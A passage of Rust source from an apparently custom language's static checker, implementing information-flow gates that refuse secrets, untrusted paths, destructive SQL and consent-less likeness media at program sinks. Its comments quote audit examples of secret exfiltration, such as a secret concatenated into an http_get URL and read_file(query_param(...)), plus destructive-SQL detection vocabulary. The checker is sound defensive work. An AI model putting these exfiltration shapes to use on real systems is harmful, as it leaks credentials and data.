                    push(i);
                }
            }
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn sink_clearance_violations(declarations: &[Declaration]) -> Vec<SinkViolation> {
    let mut violations = Vec::new();

    // ── №1056 (red-team, issue #2204): the CONTENT gate is POSITION-
    // UNIFORM — the top-level declarations join the same destructive-SQL
    // scan. The original lane walked pattern bodies only; the p17–p26
    // probes executed DDL from an entity initializer and a flow's source
    // expression with a clean check (the runtime gates refused — the
    // check layer was the blind spot, and a clean check is the PR's
    // merge currency, so the hole is a check-layer lie). The vocabulary
    // and the violation shape are the SAME ones the pattern lane fires
    // (DESTRUCTIVE_SQL_VOCAB, `irreversible-content`); the containers are
    // the declaration shapes (`entity 'a'`, `flow 'Main'`).
    for d in declarations {
        match d {
            Declaration::EntitySimple(e) => {
                let container = format!("entity '{}'", e.name);
                walk_top_level_content(&e.value, &container, &mut violations);
            }
            Declaration::Flow(f) => {
                let container = format!("flow '{}'", f.name);
                walk_top_level_content(&f.source, &container, &mut violations);
                for (_, branches) in &f.branch_defs {
                    for b in branches {
                        walk_top_level_content(&b.condition.target, &container, &mut violations);
                        walk_top_level_content(&b.condition.threshold, &container, &mut violations);
                    }
                }
            }
            _ => {}
        }
    }

    // ── Naryad #349: the duty-profile compile rules ──
    // The carrier is the `profile duty` declaration (№348/ADR-0172 §3.4):
    // `materialization: denied` makes the text-materialization of
    // private-labeled values compile errors; `surfaces: local_only`
    // makes network sinks (the №316 Network label class) compile errors.
    // Absent the declaration BOTH flags are false and this walk behaves
    // exactly as before — the existing corpus (214+ examples, legacy
    // profile included) is untouched by construction.
    let duty = crate::profile::resolve(declarations);
    let duty_materialization_denied = duty.duty_materialization_denied;
    // №1032: the user-clearance matrix — the rows consult at both the
    // direct site and the summary re-decide site.
    let user_matrix = user_matrix_of(declarations);
    let duty_surfaces_local_only = duty.duty_surfaces_local_only;

    // №332 (ADR-0164): declared origin labels — `source <origin>` /
    // `from <origin> ...` constructions carry their origin's declared
    // conf into the flow (joined with the data-flow label).
    // №387: the parallel name → kind vocabulary feeds the FlowCtx alias
    // tracking (media provenance through let-chains) and the
    // video-likeness presence gate.
    let mut origin_kind_map: BTreeMap<String, String> = BTreeMap::new();
    let origin_labels: BTreeMap<String, Label> = declarations
        .iter()
        .filter_map(|d| match d {
            Declaration::Origin(o) => {
                let conf = crate::media::parse_sensitivity(
                    &o.fields
                        .iter()
                        .find(|(k, _)| k == "label")
                        .map(|(_, v)| v.clone())
                        .unwrap_or_default(),
                )
                .ok()?;
                if let Some((_, kind)) = o.fields.iter().find(|(k, _)| k == "kind") {
                    origin_kind_map.insert(o.name.clone(), kind.clone());
                }
                Some((
                    o.name.clone(),
                    Label {
                        user: Default::default(),
                        conf,
                        integrity: crate::labels::Integrity::Trusted,
                        consent: Default::default(),
                    },
                ))
            }
            _ => None,
        })
        .collect();

    // ── Seed environment: the global entities (№951, the threat-model
    // row B8). THREE facts seed an entity, joined, and until this naryad
    // the gate read only the FIRST:
    //
    //   1. the initializer's confidentiality MARKERS (ADR-0161 §3) — a
    //      literal carrying passport/SNILS/«confidential» wording;
    //   2. the initializer's LABEL — `entity k: String = env("SP")` reads
    //      a secret, and the old seed, matching only `StringLit`, gave it
    //      bottom. That is half of pin B8;
    //   3. the DECLARED TYPE and the EXPLICIT ANNOTATION — `entity key:
    //      Secret = …` and `entity k: String<private> = …`. The annotation
    //      grammar landed with №322 and the gate never read it: a program
    //      that SAYS «this is private» was gated as public. That is the
    //      other half of B8, and the sharper half — the author did
    //      everything the language asked and got no protection.
    //
    // One-level type-alias resolution (`type Token = Secret`) comes with
    // it, since the alias is the documented way to name a secret type.
    let seed = entity_seed_env(declarations);

    fn is_sink(name: &str) -> bool {
        if matches!(
            classify(name).map(|c| c.role),
            Some(crate::builtins_classification::Role::Sink)
        ) {
            return true;
        }
        // ── №951 (the threat-model row B6): A REQUEST/RESPONSE BUILTIN IS
        // BOTH DIRECTIONS. The №316 role model names one direction per
        // builtin, so `http_get` was classified by what it RETURNS (a
        // source of remote data) and its REQUEST side — the URL, the
        // headers, the body, all of which leave the process — was never
        // gated. That is the audit's pin B6:
        //   http_get("https://x/?k=" + env("SP"))   // check passed
        //
        // The registry carries HALF of what is needed: a `Role::Source`
        // classified `Label::Network` is a builtin that SENDS a request to
        // get its answer, so its arguments are an egress position. What
        // the registry does NOT carry is a direction PER ARGUMENT — there
        // are 31 such names and their arguments are not alike. For
        // `http_get` the argument is an ADDRESS, transmitted verbatim, and
        // a secret in it is pin B6. For `call_llm` the argument is
        // natural-language CONTENT, and gating it collided head-on with
        // the literal-marker rule of ADR-0161 §3: the repository's own
        // leak fixture `n449_prompt_egress_chain` refuses on the prompt
        // literal "summarize the private document", because the word
        // «private» is a confidentiality marker. Every prompt that
        // mentions «confidential», «internal» or «passport» would refuse
        // — a wide false-positive class in a language whose primary use is
        // asking a model about text.
        //
        // So the table below names the ADDRESS/QUERY family only: the
        // shape the audit proved, where the argument is transmitted
        // verbatim to an endpoint and carries no natural-language content.
        // The content family (call_llm*, whisper_transcribe, tts_generate,
        // mcp_call, the mail/calendar/card readers) stays with the
        // `TAINT_INTERP` contour, which already reports prompt egress
        // (the №449 chain) without blocking the ordinary call.
        //
        // The real fix is the ROLE MODEL: a direction per argument, or a
        // duplex role, in the registry SSOT. That changes the shape of the
        // SSOT and is an owner-level decision — recorded as the open
        // question in ADR-0154 and in the threat-model note, not decided
        // here. The table is the honest interim: narrow, evidence-backed,
        // and each row says why it is in.
        REQUEST_EGRESS_NAMES.contains(&name)
    }

    let check_calls = |expr: &Expr,
                       container: &str,
                       env: &BTreeMap<String, Label>,
                       ctx: &FlowCtx,
                       violations: &mut Vec<SinkViolation>| {
        // ── №950 hook (б) (ADR-0154 §12.2): THE END OF THE OPEN WORLD.
        // A parameter of the callee reaches a sink inside its body; the
        // summary says WHICH sink and at WHICH position. Before this, the
        // callee's body was analyzed with that parameter at `bottom`
        // (Appendix A's open world), so the caller could hand it a secret
        // or an untrusted string and the gate stayed quiet (the audit's
        // pins B2–B4). Here the clearance is re-decided with the ACTUAL
        // argument label by the SAME `clearance_failure` the inner sink
        // would have used, so the refusal carries the inner sink's own
        // class — the №385 vocabulary stays frozen, no new `check_id`
        // (§12.4). The violation is reported at the CALL SITE, which is
        // where the offending value is chosen and where the fix belongs.
        //
        // Both call shapes carry a summary: a plain call to a pattern and
        // a QUALIFIED call to a tool method (`T.send(...)`). Leaving the
        // qualified shape out would leave the open world intact behind one
        // `tool { }` wrapper.
        #[allow(clippy::wildcard_enum_match_arm)]
        // №950: only the two CALL shapes carry a summary; every other expression kind is not a call and no security decision reads this arm
        let summarized_call: Option<(String, &Vec<Expr>)> = match expr {
            Expr::FnCall { name, args, .. } => Some((name.clone(), args)),
            Expr::QualifiedCall {
                module,
                function,
                args,
                ..
            } => Some((format!("{module}.{function}"), args)),
            _ => None,
        };
        if let Some((callee, args)) = summarized_call {
            if let Some(summary) = interproc_summary_of(&callee) {
                for (i, a) in args.iter().enumerate() {
                    let Some(facts) = summary.param_sinks.get(i) else {
                        continue;
                    };
                    if facts.is_empty() {
                        continue;
                    }
                    let label = sink_arg_label(a, env, &origin_labels);
                    for (sink, sink_arg, inner_reason, axis) in facts {
                        // The fact's own axis, and nothing else.
                        let seen = axis.view(&label);
                        // The inner site's OWN rule, re-run with the actual
                        // argument label. The clearance family re-decides
                        // through `clearance_failure` (which also yields the
                        // reason that actually fails for THIS label — it may
                        // differ from the probe's); the two non-clearance
                        // families carry their own rule and their own reason.
                        let decided: Option<&'static str> = match *inner_reason {
                            "duty-materialization" => (ctx.duty_materialization_denied
                                && seen.conf == crate::labels::Conf::Private)
                                .then_some("duty-materialization"),
                            "untrusted-file-path" => (seen.integrity
                                == crate::labels::Integrity::Untrusted)
                                .then_some("untrusted-file-path"),
                            _ => {
                                // №1059 (ZG-2, ADR-0233): the telemetry NAME
                                // position re-decides with the SAME
                                // constant-name rule the direct site applies —
                                // one rule, every lane (the param→name-arg
                                // fact keeps its class through the summary).
                                if *sink_arg == 0
                                    && crate::builtins::telemetry::TELEMETRY_NAME_SINKS
                                        .contains(&sink.as_str())
                                    && !(seen.conf == crate::labels::Conf::Public
                                        && seen.user.is_empty())
                                {
                                    Some(REASON_TELEMETRY_NAME_TAINT)
                                } else {
                                    clearance_failure(sink, &seen)
                                }
                            }
                        };
                        // №1032: the user-dimension matrix verdict on the
                        // summary path — the same one-rule check the direct
                        // site applies (one rule, every lane).
                        let user_msg = user_matrix
                            .rows
                            .get(sink.as_str())
                            .and_then(|rr| user_clearance_failure(rr, &seen, &user_matrix.ranks));
                        let internal_blocked = seen.user.contains(RESERVED_INTERNAL_LABEL)
                            && !internal_word_released(user_matrix.rows.get(sink.as_str()));
                        // №1119: the reserved `sealed` word on the
                        // summary path — the SAME no-release rule the
                        // direct site applies (one rule, every lane).
                        let sealed_blocked = seen.user.contains(RESERVED_SEALED_LABEL);
                        if let Some(reason) = decided {
                            violations.push(SinkViolation {
                                // The chain names the callee and its inner
                                // sink: the message has to say WHY a call
                                // with no sink in sight refuses (the
                                // explainable refusal contract, §12.4).
                                container: format!(
                                    "{container} → {callee}(…) → {sink} (parameter {i} reaches the sink)"
                                ),
                                fn_name: sink.clone(),
                                arg_index: *sink_arg,
                                span: expr.span().clone(),
                                label: label.clone(),
                                reason,
                                annotation: None,
                            });
                        } else if sealed_blocked {
                            // №1119: the reserved `sealed` word — the
                            // sealed holdout content reaches a program
                            // sink through the parameter summary. NO
                            // release row exists (the seal is the
                            // evaluator's capability; the gate-side
                            // vocabulary is №1126's).
                            violations.push(SinkViolation {
                                // The chain names the callee and its inner
                                // sink (the explainable refusal contract).
                                container: format!(
                                    "{container} → {callee}(…) → {sink} (parameter {i} reaches the sink)"
                                ),
                                fn_name: sink.clone(),
                                arg_index: *sink_arg,
                                span: expr.span().clone(),
                                label: label.clone(),
                                reason: REASON_USER_CLEARANCE,
                                annotation: Some(format!(
                                    "[CLEARANCE] {} -> {} (the reserved `sealed` word — the sealed holdout content (№1119) may not cross a program sink: the seal is the evaluator's capability, no policy row releases it)",
                                    seen, sink
                                )),
                            });
                        } else if internal_blocked {
                            // №1059: the reserved `internal` word on the
                            // summary path — the SAME release rule the
                            // direct site applies (one rule, every lane).
                            violations.push(SinkViolation {
                                // The chain names the callee and its inner
                                // sink (the explainable refusal contract).
                                container: format!(
                                    "{container} → {callee}(…) → {sink} (parameter {i} reaches the sink)"
                                ),
                                fn_name: sink.clone(),
                                arg_index: *sink_arg,
                                span: expr.span().clone(),
                                label: label.clone(),
                                reason: REASON_USER_CLEARANCE,
                                annotation: Some(format!(
                                    "[CLEARANCE] {} -> {} (the reserved `internal` word — the metric read (№1059, ADR-0233) reaches a public sink only through an explicit release row: `policy {{ sink {} requires internal }}`)",
                                    seen, sink, sink
                                )),
                            });
                        } else if let Some(msg) = user_msg {
                            violations.push(SinkViolation {
                                // The chain names the callee and its inner
                                // sink (the explainable refusal contract).
                                container: format!(
                                    "{container} → {callee}(…) → {sink} (parameter {i} reaches the sink)"
                                ),
                                fn_name: sink.clone(),
                                arg_index: *sink_arg,
                                span: expr.span().clone(),
                                label: label.clone(),
                                reason: REASON_USER_CLEARANCE,
                                annotation: Some(msg),
                            });
                        }
                    }
                }
            }
        }
        if let Expr::FnCall { name, args, .. } = expr {
            // ── Naryad #387 (ADR-0149 D1): VIDEO_LIKENESS_NO_CONSENT ──
            // video_render with I2V reference frames (positions 2/3 —
            // the UNTRUSTED_FRAME positions) originating from a
            // `kind: "likeness"` origin requires the likeness ritual: a
            // bound `likeness_verify` result in the body scope
            // (presence-based, the D2 honest boundary). Always a
            // compile error — no profile downgrades a deepfake gate.
            if name == "video_render" && args.len() >= 3 {
                for pos in [2usize, 3usize] {
                    if let Some(arg) = args.get(pos) {
                        let kind = media_arg_origin_kind(arg, ctx);
                        if kind.as_deref() == Some("likeness") && !ctx.token_bound {
                            violations.push(SinkViolation {
                                container: container.to_string(),
                                fn_name: name.clone(),
                                arg_index: pos,
                                span: expr.span().clone(),
                                label: sink_arg_label(arg, env, &origin_labels),
                                reason: "video-likeness-no-consent",
                                annotation: None,
                            });
                        }
                    }
                }
            }
            // ── Naryad #349: the duty-profile compile rules ──
            // (а) `surfaces: local_only` — a network-class builtin (the
            // №316 Network label, the SSOT class list) is a compile
            // error in duty mode: the background contour is local-only.
            // Fires once per call site, regardless of argument labels.
            if ctx.duty_surfaces_local_only {
                let network_classed = classify(name)
                    .map(|c| c.default_label == crate::builtins_classification::Label::Network)
                    .unwrap_or(false);
                if network_classed {
                    violations.push(SinkViolation {
                        container: container.to_string(),
                        fn_name: name.clone(),
                        arg_index: 0,
                        span: expr.span().clone(),
                        label: Label::bottom(),
                        reason: "duty-network-sink",
                        annotation: None,
                    });
                }
            }
            // (б) `materialization: denied` — lifting a private-labeled
            // value into TEXT (the canonical materializers: `str`,
            // `json_encode`) is a compile error in duty mode: the
            // background contour never renders private data, even
            // locally. The №325 sink gate does NOT catch these (the
            // materializers are Pure/Lift — the result may never
            // egress); duty mode refuses the lift itself.
            if ctx.duty_materialization_denied && matches!(name.as_str(), "str" | "json_encode") {
                for (i, a) in args.iter().enumerate() {
                    let l = sink_arg_label(a, env, &origin_labels);
                    if l.conf == crate::labels::Conf::Private {
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label: l,
                            reason: "duty-materialization",
                            annotation: None,
                        });
                    }
                }
            }
            // ── Н455 layer 4: the file-path decision position ──
            // A file-INGEST path originating from an untrusted source
            // (query_param / json_body / form_data / http_get / …) is the
            // same decision-position violation the №325 exec class pins:
            // the path CHOOSES which bytes enter the program (the audit's
            // `read_file(query_param(...))` exfiltration vector).
            // Category A `UNTRUSTED_FILE_PATH`, by analogy with
            // UNTRUSTED_EXEC_DECISION (advisory profile downgrades it the
            // same way).
            if matches!(name.as_str(), "read_file" | "read_file_tokens") {
                if let Some(a) = args.first() {
                    let l = sink_arg_label(a, env, &origin_labels);
                    if l.integrity == crate::labels::Integrity::Untrusted {
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: 0,
                            span: expr.span().clone(),
                            label: l,
                            reason: "untrusted-file-path",
                            annotation: None,
                        });
                    }
                }
            }
            // ── №1055 (red-team, issue #2203): the query() read lane
            // joins the destructive-SQL CONTENT gate. query is a SOURCE,
            // not a sink — the scan lives OUTSIDE the is_sink block (the
            // p25 leak: the read lane executed DDL verbatim with a clean
            // check). The vocabulary is the №1034 superset, the refusal
            // is the same SinkViolation shape naming the builtin, the
            // runtime twin is the db_ops query gate (the same class).
            if name == "query" {
                if let Some(Expr::StringLit { value, .. }) = args.first() {
                    // №1056: the vocabulary rides the SSOT const
                    // (DESTRUCTIVE_SQL_VOCAB) — one list, every lane.
                    if destructive_sql_hit(value) {
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: 0,
                            span: expr.span().clone(),
                            label: Label::bottom(),
                            reason: "irreversible-content",
                            annotation: None,
                        });
                    }
                }
            }
            if is_sink(name) {
                for (i, a) in args.iter().enumerate() {
                    // Destructive DB literals are gated by CONTENT (a
                    // DROP needs no tainted data to destroy state):
                    // the vocabulary is the runtime twin's population
                    // (grants.rs::extract_destructive_ops — the ops the
                    // grant algebra meters), plus the DROP-<object>
                    // superset the runtime scanner doesn't parse. The
                    // naryad-397 follow-up caught DELETE/ALTER slipping
                    // the static gate while the runtime gates metered
                    // them (the audit doc comment and REFERENCE.md
                    // always claimed DROP/DELETE/TRUNCATE/ALTER — and
                    // the bare runtime path trusts the static gate).
                    // №1034: the pg write lanes join the same CONTENT
                    // gate — the vocabulary is shared, the class is the
                    // db kind's IRREVERSIBLE_NO_GRANT (sink_kind names
                    // pg_exec/pg_exec_with_grant/pg_txn "db").
                    if matches!(
                        name.as_str(),
                        "db_execute" | "pg_exec" | "pg_exec_with_grant"
                    ) && matches!(
                        a,
                        // №1056: the SSOT vocabulary (DESTRUCTIVE_SQL_VOCAB).
                        Expr::StringLit { value, .. } if destructive_sql_hit(value)
                    ) {
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label: Label::bottom(),
                            reason: "irreversible-content",
                            annotation: None,
                        });
                        continue;
                    }
                    // №1034: the pg_txn list lane — every element is a
                    // SQL string; the destructive scan runs per element
                    // (the runtime refuses with [PG_DESTRUCTIVE_SQL]; the
                    // static gate mirrors it — one vocabulary, n52's
                    // lane-mate).
                    if name == "pg_txn" {
                        if let Expr::List { items, .. } = a {
                            let hit = items.iter().any(|it| {
                                matches!(
                                    it,
                                    // №1056: the SSOT vocabulary.
                                    Expr::StringLit { value, .. } if destructive_sql_hit(value)
                                )
                            });
                            if hit {
                                violations.push(SinkViolation {
                                    container: container.to_string(),
                                    fn_name: name.clone(),
                                    arg_index: i,
                                    span: expr.span().clone(),
                                    label: Label::bottom(),
                                    reason: "irreversible-content",
                                    annotation: None,
                                });
                                continue;
                            }
                        }
                    }
                    // ── №951: at a REQUEST position a BARE STRING LITERAL
                    // carries no program data.
                    //
                    // The literal-marker rule of ADR-0161 §3 reads a bare
                    // literal's WORDING: «internal», «private», «secret»
                    // in it mean «the destination is internal
                    // infrastructure, and the destination IS the leak
                    // vector». That rule is about a SINK's address, and it
                    // stays exactly where it was. At a request position it
                    // misfires: the project's own hardening test calls
                    // `http_get(".../private/data", {robots: true})` and
                    // expects the runtime's typed `[HTTP_ROBOTS_DENIED]`,
                    // and a path segment named `/private/` turned it into a
                    // static PII refusal. A URL an author typed is author
                    // text, not data that flowed from a source — pin B6 is
                    // about `"…?k=" + env("KEY")`, a CONCATENATION, where
                    // the secret and not the wording supplies the label.
                    //
                    // So: at a request position a bare literal is bottom,
                    // and every other shape keeps the full rule.
                    let label =
                        if sink_kind(name) == "request" && matches!(a, Expr::StringLit { .. }) {
                            Label::bottom()
                        } else {
                            sink_arg_label(a, env, &origin_labels)
                        };
                    // ── Naryad #387: the generalized media-sink egress ──
                    // media_save accepts a private/camera-origin handle
                    // when the author holds a legal credential: a
                    // non-empty consent scope (№335 consent_grant), or
                    // the likeness ritual (a bound likeness_verify
                    // result) for camera/likeness-kind origins. The
                    // public label and the poisoned refusal are
                    // UNCHANGED — the gate stays fail-closed (no
                    // credential, no egress).
                    if name == "media_save" {
                        if label.conf == crate::labels::Conf::Poisoned {
                            violations.push(SinkViolation {
                                container: container.to_string(),
                                fn_name: name.clone(),
                                arg_index: i,
                                span: expr.span().clone(),
                                label,
                                reason: "poisoned",
                                annotation: None,
                            });
                            continue;
                        }
                        let kind = media_arg_origin_kind(a, ctx);
                        let consented = !label.consent.is_empty();
                        let likenessed =
                            matches!(kind.as_deref(), Some("likeness") | Some("camera"))
                                && ctx.token_bound;
                        if label.conf != crate::labels::Conf::Public && !consented && !likenessed {
                            violations.push(SinkViolation {
                                container: container.to_string(),
                                fn_name: name.clone(),
                                arg_index: i,
                                span: expr.span().clone(),
                                label,
                                reason: "private-egress",
                                annotation: None,
                            });
                        }
                        continue;
                    }
                    // ── №1059 (ZG-2, issue #2207, ADR-0233): the telemetry
                    // NAME rule — argument #0 of the journal-writing
                    // telemetry builtins rides the stderr journal verbatim
                    // (ADR-0228), so a user-label join into the name is a
                    // leak channel (`metric_counter("spot:" + grid_id, 1)`
                    // conducts `area` past every confidentiality gate — the
                    // user dimension is invisible to the fixed "log" class).
                    // The name must be a literal (bottom) or a fully public
                    // value; the integrity axis stays ungated (the №951 lane
                    // reasoning — the request data in a log line is the
                    // lane's primary use).
                    if i == 0
                        && crate::builtins::telemetry::TELEMETRY_NAME_SINKS.contains(&name.as_str())
                    {
                        let name_clean =
                            label.conf == crate::labels::Conf::Public && label.user.is_empty();
                        if !name_clean {
                            violations.push(SinkViolation {
                                container: container.to_string(),
                                fn_name: name.clone(),
                                arg_index: i,
                                span: expr.span().clone(),
                                label: label.clone(),
                                reason: REASON_TELEMETRY_NAME_TAINT,
                                annotation: Some(format!(
                                    "[TELEMETRY_NAME_TAINT] {} -> {} (argument #1 is the journal name — it must be a literal or a public value; the value carries {})",
                                    label, name, label
                                )),
                            });
                            continue;
                        }
                    }
                    // №1032: the user-dimension matrix verdict — computed
                    // BEFORE the fixed-gate branch (the fixed push moves the
                    // label); reported only when the fixed gate stayed silent
                    // (one finding per site — the fixed refusal already blocks).
                    let user_msg = user_matrix
                        .rows
                        .get(name.as_str())
                        .and_then(|rr| user_clearance_failure(rr, &label, &user_matrix.ranks));
                    let internal_blocked = label.user.contains(RESERVED_INTERNAL_LABEL)
                        && !internal_word_released(user_matrix.rows.get(name.as_str()));
                    // №1119: the reserved `sealed` word — NO release
                    // exists (the seal is the evaluator's capability;
                    // a program policy row is vocabulary, not a
                    // release). Checked BEFORE the fixed gate reports:
                    // the branch fires only when the fixed gate stayed
                    // silent (one finding per site — the same posture
                    // the internal branch runs).
                    let sealed_blocked = label.user.contains(RESERVED_SEALED_LABEL);
                    if let Some(reason) = clearance_failure(name, &label) {
                        // ── №729 (gh#1350 Ask 2, the owner verbatim (a)):
                        // the sanctioned read-back pair — the destructive
                        // lookup key originating from the SAME domain's
                        // Source clears. The key never persists (the pair
                        // table's match-only mechanism fact). Poisoned
                        // clears nothing anywhere (ADR-0154 §2.1) — the
                        // exemption never overrides quarantine.
                        if label.conf != crate::labels::Conf::Poisoned
                            && readback_pair_clears(name, i, a, ctx)
                        {
                            continue;
                        }
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label,
                            reason,
                            annotation: None,
                        });
                    } else if sealed_blocked {
                        // ── №1119: the reserved `sealed` word — the
                        // sealed holdout content reaches a program sink.
                        // NO release row exists (unlike `internal`): the
                        // gate reads the holdout, the program never
                        // re-uses the content. The verdict rides the
                        // existing user-clearance family (no new
                        // check_id, §12.4).
                        let msg = format!(
                            "[CLEARANCE] {} -> {} (the reserved `sealed` word — the sealed holdout content (№1119) may not cross a program sink: the seal is the evaluator's capability, no policy row releases it)",
                            label, name
                        );
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label,
                            reason: REASON_USER_CLEARANCE,
                            annotation: Some(msg),
                        });
                    } else if internal_blocked {
                        // ── №1059: the reserved `internal` word — the
                        // metric-read value (the contagion rides the join)
                        // reaches a public sink. The release is the
                        // program's EXPLICIT №1032 row; the verdict rides
                        // the existing user-clearance family (no new
                        // check_id, §12.4).
                        let msg = format!(
                            "[CLEARANCE] {} -> {} (the reserved `internal` word — the metric read (№1059, ADR-0233) reaches a public sink only through an explicit release row: `policy {{ sink {} requires internal }}`)",
                            label, name, name
                        );
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label,
                            reason: REASON_USER_CLEARANCE,
                            annotation: Some(msg),
                        });
                    } else if let Some(msg) = user_msg {
                        violations.push(SinkViolation {
                            container: container.to_string(),
                            fn_name: name.clone(),
                            arg_index: i,
                            span: expr.span().clone(),
                            label,
                            reason: REASON_USER_CLEARANCE,
                            annotation: Some(msg),
                        });
                    }
                }
            }
        }
    };

    #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
    fn walk_expr(
        expr: &Expr,
        container: &str,
        env: &BTreeMap<String, Label>,
        origin_labels: &BTreeMap<String, Label>,
        ctx: &FlowCtx,
        check: SinkCheck,
        violations: &mut Vec<SinkViolation>,
    ) {
        check(expr, container, env, ctx, violations);
        match expr {
            Expr::FnCall { args, .. } | Expr::QualifiedCall { args, .. } => {
                for a in args {
                    walk_expr(a, container, env, origin_labels, ctx, check, violations);
                }
            }
            Expr::BinaryOp { left, right, .. } => {
                walk_expr(left, container, env, origin_labels, ctx, check, violations);
                walk_expr(right, container, env, origin_labels, ctx, check, violations);
            }
            Expr::IfElse {
                condition,
                then_branch,
                else_branch,
                ..
            } => {
                walk_expr(
                    condition,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                );
                walk_expr(
                    then_branch,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                );
                walk_expr(
                    else_branch,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                );
            }
            Expr::BlockIfElse {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                // Expression position: env side effects of the branches do
                // not escape (№323 D5) — analyze the branches on forks.
                walk_expr(
                    condition,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                );
                let mut env_t = env.clone();
                let mut ctx_t = ctx.clone();
                walk_stmts(
                    then_body,
                    container,
                    &mut env_t,
                    origin_labels,
                    &mut ctx_t,
                    check,
                    violations,
                );
                for (_, b) in else_ifs {
                    let mut env_b = env.clone();
                    let mut ctx_b = ctx.clone();
                    walk_stmts(
                        b,
                        container,
                        &mut env_b,
                        origin_labels,
                        &mut ctx_b,
                        check,
                        violations,
                    );
                }
                if let Some(eb) = else_body {
                    let mut env_e = env.clone();
                    // №387: conservative fork (branch-local ctx discarded).
                    let mut ctx_e = ctx.clone();
                    walk_stmts(
                        eb,
                        container,
                        &mut env_e,
                        origin_labels,
                        &mut ctx_e,
                        check,
                        violations,
                    );
                }
            }
            Expr::Try { expr, .. } => {
                walk_expr(expr, container, env, origin_labels, ctx, check, violations)
            }
            Expr::List { items, .. } => {
                for i in items {
                    walk_expr(i, container, env, origin_labels, ctx, check, violations);
                }
            }
            Expr::StructLit { fields, .. } => {
                for v in fields.values() {
                    walk_expr(v, container, env, origin_labels, ctx, check, violations);
                }
            }
            Expr::IndexAccess { object, index, .. } => {
                walk_expr(
                    object,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                );
                walk_expr(index, container, env, origin_labels, ctx, check, violations);
            }
            Expr::FieldAccess { object, .. } => walk_expr(
                object,
                container,
                env,
                origin_labels,
                ctx,
                check,
                violations,
            ),
            _ => {}
        }
    }

    #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
    fn walk_stmts(
        stmts: &[Statement],
        container: &str,
        env: &mut BTreeMap<String, Label>,
        origin_labels: &BTreeMap<String, Label>,
        ctx: &mut FlowCtx,
        check: SinkCheck,
        violations: &mut Vec<SinkViolation>,
    ) {
        for stmt in stmts {
            match stmt {
                Statement::LetBinding { name, value, .. }
                | Statement::Assign { name, value, .. } => {
                    walk_expr(value, container, env, origin_labels, ctx, check, violations);
                    // Track the binding (flow-sensitive overwrite, №323
                    // LetBinding/Assign contract) so later sink calls see
                    // the carried label.
                    let label = sink_arg_label(value, env, origin_labels);
                    env.insert(name.clone(), label);
                    // ── Naryad #387: the FlowCtx update ──
                    // (a) alias tracking: a let-bound copy of a media
                    // handle keeps its origin kind (the alias-invariance
                    // contract — taint/consent/provenance never detach
                    // through let-chains);
                    // (b) token presence: a bound `likeness_verify`
                    // result marks the scope as likeness-cleared.
                    if let Expr::FnCall { name: callee, .. } = value {
                        if callee == "likeness_verify" {
                            ctx.token_bound = true;
                        }
                    }
                    match value {
                        Expr::HandleSource { origin, .. } => {
                            match ctx.origin_kind_map.get(origin).cloned() {
                                Some(kind) => {
                                    ctx.origin_kinds.insert(name.clone(), kind);
                                }
                                None => {
                                    ctx.origin_kinds.remove(name);
                                }
                            }
                        }
                        Expr::ProvBind { origin, .. } => {
                            match ctx.origin_kind_map.get(origin).cloned() {
                                Some(kind) => {
                                    ctx.origin_kinds.insert(name.clone(), kind);
                                }
                                None => {
                                    ctx.origin_kinds.remove(name);
                                }
                            }
                        }
                        Expr::Ident { name: src_name, .. } => {
                            match ctx.origin_kinds.get(src_name).cloned() {
                                Some(kind) => {
                                    ctx.origin_kinds.insert(name.clone(), kind);
                                }
                                None => {
                                    ctx.origin_kinds.remove(name);
                                }
                            }
                        }
                        _ => {
                            ctx.origin_kinds.remove(name);
                        }
                    }
                    // ── №729: the read-back domain tracking — a value
                    // from a paired Source (a direct call) or a
                    // domain-carrying chain (let / field / `to_string`)
                    // keeps the domain; ANY other binding drops it
                    // (fail-closed, the №387 alias posture).
                    {
                        let domain = if let Expr::FnCall { name: callee, .. } = value {
                            READBACK_PAIRS
                                .iter()
                                .find(|p| p.source == callee.as_str())
                                .map(|p| p.domain.to_string())
                                .or_else(|| readback_domain(value, ctx))
                        } else {
                            readback_domain(value, ctx)
                        };
                        match domain {
                            Some(d) => {
                                ctx.readback_domains.insert(name.clone(), d);
                            }
                            None => {
                                ctx.readback_domains.remove(name);
                            }
                        }
                    }
                }
                Statement::Each {
                    variable,
                    iterable,
                    body,
                    ..
                }
                | Statement::EachWithIndex {
                    item_var: variable,
                    iterable,
                    body,
                    ..
                } => {
                    walk_expr(
                        iterable,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    // The iterant is bound for the body only (scope-local,
                    // №323 Each contract) — analyze the body with a fork.
                    let mut env_body = env.clone();
                    env_body.insert(
                        variable.clone(),
                        sink_arg_label(iterable, env, origin_labels),
                    );
                    let mut ctx_body = ctx.clone();
                    match media_arg_origin_kind(iterable, ctx) {
                        Some(kind) => {
                            ctx_body.origin_kinds.insert(variable.clone(), kind);
                        }
                        None => {
                            ctx_body.origin_kinds.remove(variable);
                        }
                    }
                    // ── №729: the iterant carries the paired Source's
